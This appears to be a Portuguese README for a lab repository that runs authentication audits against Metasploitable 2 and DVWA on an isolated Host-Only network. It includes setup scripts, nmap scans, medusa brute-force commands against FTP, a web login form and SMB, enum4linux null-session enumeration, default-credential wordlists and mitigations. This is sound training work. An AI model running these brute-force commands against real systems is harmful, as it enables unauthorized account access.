# Laboratório de Auditoria de Autenticação e Mitigação (Metasploitable 2 / DVWA)

Projeto prático de cibersegurança em rede *Host-Only* (VirtualBox) com **Kali Linux**, **Metasploitable 2** e **DVWA**, combinando documentação de testes, [requirements.txt](requirements.txt) com `.venv` e scripts que persistem alvos e portas em [config/targets.json](config/targets.json).

> **Aviso Ético:** Uso restrito a laboratório isolado e autorizado em rede *Host-Only*. Não execute contra sistemas externos ou sem permissão explícita.

## Estrutura do Repositório

```text
lab-bruteforce-medusa-metasploitable/
├── README.md
├── LICENSE
├── .gitignore
├── requirements.txt
├── config/
│   └── targets.json
├── wordlists/
│   ├── users_lab.txt
│   └── passwords_lab.txt
├── scripts/
│   ├── setup_env.sh
│   ├── recon_check.sh
│   └── parse_enum.py
└── images/
    ├── 01_host_only_network.png
    ├── 01_1_metasploitable2.png
    ├── 02_medusa_ftp.png
    └── 03_dvwa_login_test.png
```
## Configuração do Ambiente (.venv)

Execute o script `scripts/setup_env.sh` a partir da raiz do repositório para criar `scripts/.venv`, instalar as dependências de `requirements.txt` e ajustar as permissões de execução:

```bash
bash scripts/setup_env.sh
source scripts/.venv/bin/activate
```
(Caso prefira rodar manualmente: `python3 -m venv scripts/.venv, source scripts/.venv/bin/activate, pip install -r requirements.txt` e `chmod +x scripts/recon_check.sh`.)

## Uso dos Scripts

Os alvos e portas persistidos ficam em [config/targets.json](config/targets.json), e as listas de teste em [wordlists/users_lab.txt](wordlists/users_lab.txt) e [wordlists/passwords_lab.txt](wordlists/passwords_lab.txt). As capturas de tela ficam em [images/](images/).

### 1. [scripts/setup_env.sh](scripts/setup_env.sh)

Prepara o ambiente local do projeto de forma repetível:

- Cria o ambiente virtual isolado em [`scripts/.venv`](scripts/.venv) (caso ainda não exista).

- Atualiza o `pip` dentro do `.venv` e instala os pacotes listados em requirements.txt.

- Aplica permissão de execução (`chmod +x`) em [scripts/recon_check.sh](scripts/recon_check.sh) e no próprio `setup_env.sh`.

### 2. [scripts/recon_check.sh](scripts/recon_check.sh)
Verifica conectividade básica (ping) e disponibilidade das portas TCP configuradas nos alvos da rede Host-Only:

- Primeira execução (ou adição de novos alvos/portas): informe `--ip` e `--ports` para persistir em [config/targets.json](config/targets.json).

- Execuções seguintes: omita `--ip` e `--ports` para reutilizar todos os IPs e portas salvos em [config/targets.json](config/targets.json).

### 3. [scripts/parse_enum.py](scripts/parse_enum.py)

Gerencia o mesmo escopo persistido em [config/targets.json](config/targets.json) (adicionando novos IPs/portas quando passados ou lendo os já salvos quando omitidos), exibe recomendações defensivas por porta/serviço e, quando `--log` é informado, resume linhas relevantes de arquivos de saída de enumeração (como `enum4_output.txt`).

## Persistência de IPs e Portas em JSON

Na primeira execução, informe `--ip` e `--ports` para salvar em [config/targets.json](config/targets.json):

```bash
./scripts/recon_check.sh --ip 192.168.56.101 --ports 21,80,139,445
python3 scripts/parse_enum.py --ip 192.168.56.101 --ports 21,80,139,445
```

Nas execuções seguintes, omita os parâmetros para reutilizar automaticamente todos os IPs e portas salvos:

```bash
./scripts/recon_check.sh
python3 scripts/parse_enum.py
```

Para resumir um arquivo de log local com o script Python:

```bash
python3 scripts/parse_enum.py --log enum4_output.txt
```

## Execução Manual no Kali Linux (Sem Scripts)

Antes de rodar qualquer teste, confira o IP da interface de rede do laboratório com ifconfig (ou ip a) e garanta que o alvo (192.168.56.101) esteja em rede Host-Only isolada.

### 1. Descoberta e enumeração de serviços com nmap

```bash
sudo apt update && sudo apt install -y nmap medusa
nmap -v -sn 192.168.56.0/24
nmap -v -sV 192.168.56.101 -p 21,22,23,80,139,445,3306
```

### 2. Preparação das wordlists locais

```bash
printf "user\nmsfadmin\nadmin\nroot\n" > wordlists/users_lab.txt
printf "123456\npassword\nqwerty\nmsfadmin\n" > wordlists/passwords_lab.txt
```

### 3. Ataque de força bruta em FTP com medusa

```bash
medusa -h 192.168.56.101 -U wordlists/users_lab.txt -P wordlists/passwords_lab.txt -M ftp -t 6
ftp 192.168.56.101
```

### 4. Tentativa de login em formulário web (DVWA) com medusa

```bash
medusa -h 192.168.56.101 -U wordlists/users_lab.txt -P wordlists/passwords_lab.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=""&password=""&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

### 5. Enumeração SMB e password spraying com medusa

```bash
enum4linux -a -u "" -p "" 192.168.56.101 | tee enum4_output.txt
smbclient -L //192.168.56.101 -U msfadmin
medusa -h 192.168.56.101 -U wordlists/users_lab.txt -P wordlists/passwords_lab.txt -M smbnt -t 2
```

## Resumo de Cenários e Mitigações

- FTP: Evitar protocolos em texto claro (preferir SFTP/FTPS), restringir acesso por rede e aplicar limitação/bloqueio de tentativas.

- DVWA (Formulário Web): Aplicar rate limiting/bloqueio temporário ou CAPTCHA após falhas consecutivas, hashing robusto de senhas e MFA.

- SMB: Desativar sessões nulas e versões legadas inseguras do protocolo, segmentar a rede e reforçar políticas de senhas.

## Licença
Distribuído sob a licença MIT. Veja os termos completos em [LICENSE](LICENSE).